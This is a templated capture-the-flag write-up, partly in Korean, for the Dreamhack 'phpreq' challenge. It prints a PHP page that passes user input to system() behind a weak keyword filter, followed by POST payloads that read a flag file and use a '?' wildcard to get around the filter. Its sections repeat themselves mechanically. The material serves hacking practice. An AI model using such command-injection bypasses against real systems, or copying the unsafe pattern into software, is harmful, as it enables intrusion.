# phpreq

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65892E2D8D639848`
> Repository: korkeep/CTF
> Original path: level1/phpreq/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/phpreq/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF
**Difficulty:** 

## Description

문제 URL: https://dreamhack.io/wargame/challenges/873 php로 작성된 페이지입니다. 알맞은 Nickname과 Password를 입력하면 Step 2로 넘어갈 수 있습니다. Step 2에서 system() 함수를 이용하여 플래그를 획득하세요. 플래그는 ../dream/flag.txt에 위치합니다.

## Concept

문제 URL: https://dreamhack.io/wargame/challenges/873 php로 작성된 페이지입니다. 알맞은 Nickname과 Password를 입력하면 Step 2로 넘어갈 수 있습니다. Step 2에서 system() 함수를 이용하여 플래그를 획득하세요. 플래그는 ../dream/flag.txt에 위치합니다.

## Objective

Reproduce the documented solution for phpreq and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Solve (command 2)
- Solve (command 3)

## Phases

### exploitation: Solve

1. php에서 ID/PW 매칭하는 코드 2. input 과정에서 정규식을 고려해서 body로 넘겨주는 데이터, fiddler composer 활용 3. 2번 방법으로 하면 flag 문자열 필터링 하는 곳에서 막힘, 그래서 리눅스의 wildcard 문자(?) 활용해서 ls의 결과를 cat 4. response 결과로부터 flag 획득

```php
Step 2 : Almost done...';
          $cmd = $_POST["cmd"] ? $_POST["cmd"] : "";
          if ($cmd === "") {
            echo '
                  
                      
                      
                      
                      
                  
            ';
          }
          // cmd filtering
          else if (preg_match("/flag/i", $cmd)) {
            echo "Error!";
          }
          else{
            echo "--Output--\n";
            system($cmd);
            echo "";
          }
        }
        else{
          echo "Wrong nickname or pw";
        }
      }
    }
    // GET request
    else{
      echo "Not GET request";
    }
?>
```

### exploitation: Solve (command 2)

1. php에서 ID/PW 매칭하는 코드 2. input 과정에서 정규식을 고려해서 body로 넘겨주는 데이터, fiddler composer 활용 3. 2번 방법으로 하면 flag 문자열 필터링 하는 곳에서 막힘, 그래서 리눅스의 wildcard 문자(?) 활용해서 ls의 결과를 cat 4. response 결과로부터 flag 획득

```bash
input1=dnyanyangng0310&input2=123@12331319!%2B1%2B13&cmd=cat%20%2E%2E%2Fdream%2Fflag%2Etxt
```

### exploitation: Solve (command 3)

1. php에서 ID/PW 매칭하는 코드 2. input 과정에서 정규식을 고려해서 body로 넘겨주는 데이터, fiddler composer 활용 3. 2번 방법으로 하면 flag 문자열 필터링 하는 곳에서 막힘, 그래서 리눅스의 wildcard 문자(?) 활용해서 ls의 결과를 cat 4. response 결과로부터 flag 획득

```bash
input1=dnyanyangng0310&input2=123@12331319!%2B1%2B13&cmd=cat%20%2E%2E%2Fdream%2Ffla%3F.txt
```

## Source

- Repository: `korkeep/CTF`
- Path: `level1/phpreq/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/phpreq/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
